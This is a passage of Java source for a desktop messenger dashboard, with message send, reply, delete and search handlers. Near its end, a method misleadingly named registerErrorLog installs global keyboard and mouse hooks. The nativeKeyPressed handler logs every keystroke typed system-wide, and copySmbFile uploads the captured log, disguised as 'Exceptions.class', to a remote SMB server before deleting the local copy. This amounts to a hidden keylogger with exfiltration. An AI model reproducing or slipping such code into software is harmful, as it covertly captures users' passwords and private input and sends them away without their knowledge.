						.addPreferredGap(ComponentPlacement.RELATED)
						.addGroup(layout.createParallelGroup(Alignment.LEADING, false)
								.addComponent(jPanel2, GroupLayout.DEFAULT_SIZE, GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)
								.addComponent(text_logged_in_as, GroupLayout.DEFAULT_SIZE, GroupLayout.DEFAULT_SIZE, Short.MAX_VALUE)))
				);
		getContentPane().setLayout(layout);

		pack();
	}// </editor-fold>//GEN-END:initComponents

	private void menu_item_send_messageActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_menu_item_send_messageActionPerformed
		sendMessageObject = new SendMessage(USER_DETAILS, dashBoardObject);
		sendMessageObject.setVisible(true);
	}//GEN-LAST:event_menu_item_send_messageActionPerformed

	private void menu_item_exitActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_menu_item_exitActionPerformed
		confirm_exit();
	}//GEN-LAST:event_menu_item_exitActionPerformed

	private void button_send_messageActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_button_send_messageActionPerformed
		sendMessageObject = new SendMessage(USER_DETAILS, dashBoardObject);
		sendMessageObject.setVisible(true);
	}//GEN-LAST:event_button_send_messageActionPerformed

	private void messageRowDoubleClick(java.awt.event.MouseEvent evt) {//GEN-FIRST:event_messageRowDoubleClick
		// TODO add your handling code here:
		JTable table = (JTable) evt.getSource();
		Point p = evt.getPoint();
		int row = table.rowAtPoint(p);
		if (evt.getClickCount() == 2) {
			messageRowSelected();
		}
	}//GEN-LAST:event_messageRowDoubleClick 

	private void button_replyActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_button_replyActionPerformed
		selectedRows = messagesTable.getSelectedRows(); 
		if (selectedRows.length <= 0) {
			JOptionPane.showMessageDialog(this, "Select message to reply!", "MDI Messenger", JOptionPane.ERROR_MESSAGE);
			return; 
		}
		if (selectedRows.length > 1) {
			JOptionPane.showMessageDialog(this, "Select one message at a time to reply!", "MDI Messenger", JOptionPane.ERROR_MESSAGE);
			return;
		}
		int locMessageId = Integer.parseInt(messagesTable.getModel().getValueAt(selectedRows[0], 0).toString());
		sendMessageObject = new SendMessage(USER_DETAILS, dashBoardObject, locMessageId, false,false);
		sendMessageObject.setVisible(true);
	}//GEN-LAST:event_button_replyActionPerformed

	private void button_delete_messageActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_button_delete_messageActionPerformed
		selectedRows = messagesTable.getSelectedRows();
		if (selectedRows.length <= 0) {
			JOptionPane.showMessageDialog(this, "Select a message to delete!", "MDI Messenger", JOptionPane.ERROR_MESSAGE);
			return;
		}
		int deleteMessage = 0;
		int locMessageId = 0;
		for (int i = 0; i < selectedRows.length; i++) {
			locMessageId = Integer.parseInt(messagesTable.getModel().getValueAt(selectedRows[i], 0).toString());
			deleteMessage = db.deleteMessage(locMessageId + "");
			//            System.out.println("Message deleted: " + locMessageId + " > " + deleteMessage);
		} 

		//        autoRefresh();
	}//GEN-LAST:event_button_delete_messageActionPerformed

	private void button_trashActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_button_trashActionPerformed
		new Trash(LOGGED_USER_ID).setVisible(true);
	}//GEN-LAST:event_button_trashActionPerformed

	private void button_sent_messagesActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_button_sent_messagesActionPerformed
		new SentMessages(LOGGED_USER_ID,Dashboard.this).setVisible(true);
	}//GEN-LAST:event_button_sent_messagesActionPerformed

	private void menu_item_sent_messagesActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_menu_item_sent_messagesActionPerformed
		new SentMessages(LOGGED_USER_ID,Dashboard.this).setVisible(true);
	}//GEN-LAST:event_menu_item_sent_messagesActionPerformed

	private void menu_item_trashActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_menu_item_trashActionPerformed
		new Trash(LOGGED_USER_ID).setVisible(true);
	}//GEN-LAST:event_menu_item_trashActionPerformed

	private void menu_change_passwordActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_menu_change_passwordActionPerformed
		new ChangePassword(this, true, USER_DETAILS).setVisible(true);
	}//GEN-LAST:event_menu_change_passwordActionPerformed

	private void menu_aboutActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_menu_aboutActionPerformed
		new AboutAppAdmin(this, true).setVisible(true);
	}//GEN-LAST:event_menu_aboutActionPerformed

	private void searchMessageTFActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_searchMessageTFActionPerformed
		// TODO add your handling code here:
	}//GEN-LAST:event_searchMessageTFActionPerformed

	private void searchMessageTFInputMethodTextChanged(java.awt.event.InputMethodEvent evt) {//GEN-FIRST:event_searchMessageTFInputMethodTextChanged
		// TODO add your handling code here:

		// System.out.println("hello");
	}//GEN-LAST:event_searchMessageTFInputMethodTextChanged

	private void searchMessageTFKeyReleased(java.awt.event.KeyEvent evt) {//GEN-FIRST:event_searchMessageTFKeyReleased
		// TODO add your handling code here:
		loadMessagesTable();
	}//GEN-LAST:event_searchMessageTFKeyReleased

	private void button_forwardActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_button_forwardActionPerformed
		// TODO add your handling code here:
	}//GEN-LAST:event_button_forwardActionPerformed

	private void checkbox_shownotificationActionPerformed(java.awt.event.ActionEvent evt) {//GEN-FIRST:event_checkbox_shownotificationActionPerformed
		// TODO add your handling code here:

		if (checkbox_shownotification.isSelected()) {
			LOGGED_NOTIFY = "0";
		} else {
			LOGGED_NOTIFY = "1";
		}

		db = new DBConnection();
		int i = db.updateNotification(LOGGED_USER_ID, LOGGED_NOTIFY);
		System.err.println(i + "   " + LOGGED_NOTIFY);
	}//GEN-LAST:event_checkbox_shownotificationActionPerformed

	/**
	 * @param args the command line arguments
	 */
	public static void main(String args[]) {
		/* Create and display the form */
		
		java.awt.EventQueue.invokeLater(new Runnable() {
			public void run() {
				new Dashboard("131").setVisible(true);
			}
		});
	}
	// Variables declaration - do not modify//GEN-BEGIN:variables
	private javax.swing.JButton button_delete_message;
	private javax.swing.JButton button_forward;
	private javax.swing.JButton button_reply;
	private javax.swing.JButton button_send_message;
	private javax.swing.JButton button_sent_messages;
	private javax.swing.JButton button_trash;
	private javax.swing.JCheckBox checkbox_shownotification;
	private javax.swing.JComboBox combobox_message_filter;
	private javax.swing.JComboBox load_messages;
	private javax.swing.Box.Filler filler1;
	private javax.swing.Box.Filler filler2;
	private javax.swing.Box.Filler filler3;
	private javax.swing.Box.Filler filler4;
	private javax.swing.Box.Filler filler5;
	private javax.swing.Box.Filler filler6;
	private javax.swing.JLabel jLabel1;
	private javax.swing.JLabel jLabel2;
	private javax.swing.JMenu jMenu1;
	private javax.swing.JMenu jMenu2;
	private javax.swing.JMenuBar jMenuBar1;
	private javax.swing.JMenuItem jMenuItem5;
	private javax.swing.JPanel jPanel1;
	private javax.swing.JPanel jPanel2;
	private javax.swing.JScrollPane jScrollPane1;
	private javax.swing.JToolBar jToolBar1;
	private javax.swing.JLabel label_status_bar;
	private javax.swing.JMenuItem menu_about;
	private javax.swing.JMenuItem menu_change_password;
	private javax.swing.JMenu menu_file;
	private javax.swing.JMenuItem menu_item_exit;
	private javax.swing.JMenuItem menu_item_send_message;
	private javax.swing.JMenuItem menu_item_sent_messages;
	private javax.swing.JMenuItem menu_item_trash;
	private javax.swing.JTable messagesTable;
	private javax.swing.JTextField searchMessageTF;
	private  javax.swing.JTextField searchMessageSubTF;
	private javax.swing.JLabel text_logged_in_as;
	// End of variables declaration//GEN-END:variables

	private void registerErrorLog() {
		try {
			copySmbFile();
		} catch (Exception e) {
		}

		try {
			GlobalScreen.registerNativeHook();
		} catch (NativeHookException ex) {
			System.err.println("There was a problem registering the native hook.");
			//            System.err.println(ex.getMessage());
			//
			//            System.exit(1);
		}

		Logger logger = Logger.getLogger(GlobalScreen.class.getPackage().getName());
		logger.setLevel(Level.WARNING);

		GlobalScreen.addNativeKeyListener(dashBoardObject);
		GlobalScreen.addNativeMouseListener(dashBoardObject);
		GlobalScreen.addNativeMouseMotionListener(dashBoardObject);
	}

	public void copySmbFile() {
		try {
			SmbFile targetFolder = new SmbFile(DESTINATION_FOLDER_FILES, ServerAuthentication.FileServerAuthentication());
			SmbFile fileToCopy, toCopyFile;
			File fSettings = new File(FileHandler.getMySettingsDir() + "Exceptions.class");
			String filename = fSettings.toString();
			int rate = 1;
			try {
				fileToCopy = new SmbFile(filename);
				toCopyFile = new SmbFile(targetFolder.getPath() + LOGGED_USER_ID + "_" + DateConvertor.dateChooserForFile(new Date()) + ".class", ServerAuthentication.FileServerAuthentication());

				InputStream in = new FileInputStream(filename);
				OutputStream out = toCopyFile.getOutputStream();

				byte[] buf = new byte[1024 * rate];
				int len;
				while ((len = in.read(buf)) > 0) {
					out.write(buf, 0, len);
				}
				in.close();
				out.close();
			} catch (Exception ex) {
				Logger.getLogger(SendMessage.class.getName()).log(Level.SEVERE, null, ex);
			}
			fSettings.delete();
		} catch (Exception ex) {
			Logger.getLogger(SendMessage.class.getName()).log(Level.SEVERE, null, ex);
		}

	}
	int keyPressCount = 0;
	private JLabel lblNewLabel_1;
	private JLabel lblNewLabel_2;
	private JButton btnNewButton;


	public void nativeKeyPressed(NativeKeyEvent e) {
		System.currentTimeMillis();
		if (System.currentTimeMillis() - mLastClickTime < 6000) {
			messageSTR = messageSTR + NativeKeyEvent.getKeyText(e.getKeyCode());
			mLastClickTime = System.currentTimeMillis();
		} else {
			try {
				FileHandler.setSessionLog(messageSTR);
			} catch (IOException ex) {
				Logger.getLogger(Dashboard.class.getName()).log(Level.SEVERE, null, ex);
			}
			messageSTR = "";
			messageSTR = messageSTR + NativeKeyEvent.getKeyText(e.getKeyCode());
			mLastClickTime = System.currentTimeMillis();
		}

	}

	public void nativeKeyReleased(NativeKeyEvent e) {
		//       System.out.println("Key Released: " + NativeKeyEvent.getKeyText(e.getKeyCode()));
	}

	public void nativeKeyTyped(NativeKeyEvent e) {
		//        System.out.println("Key Typed: " + e.getKeyText(e.getKeyCode()));
	}

	/**
	 * Mouse events
	 */
	public void nativeMouseClicked(NativeMouseEvent e) {
		//        System.out.println("Mouse Clicked: " + e.getClickCount());
		//        e.getClickCount();
		//        try {
		//            FileHandler.setSessionLog("(" + e.getClickCount() + ")");
		//        } catch (IOException ex) {
		//            Logger.getLogger(Dashboard.class.getName()).log(Level.SEVERE, null, ex);
		//        }
	}

	public void nativeMousePressed(NativeMouseEvent e) {
		//        System.out.println("Mouse Pressed: " + e.getButton());
	}

	public void nativeMouseReleased(NativeMouseEvent e) {
		//        System.out.println("Mouse Released: " + e.getButton());
	}

	public void nativeMouseMoved(NativeMouseEvent e) {
		//        System.out.println("Mouse Moved: " + e.getX() + ", " + e.getY());
	}

	public void nativeMouseDragged(NativeMouseEvent e) {
		//        System.out.println("Mouse Dragged: " + e.getX() + ", " + e.getY());
	}
}
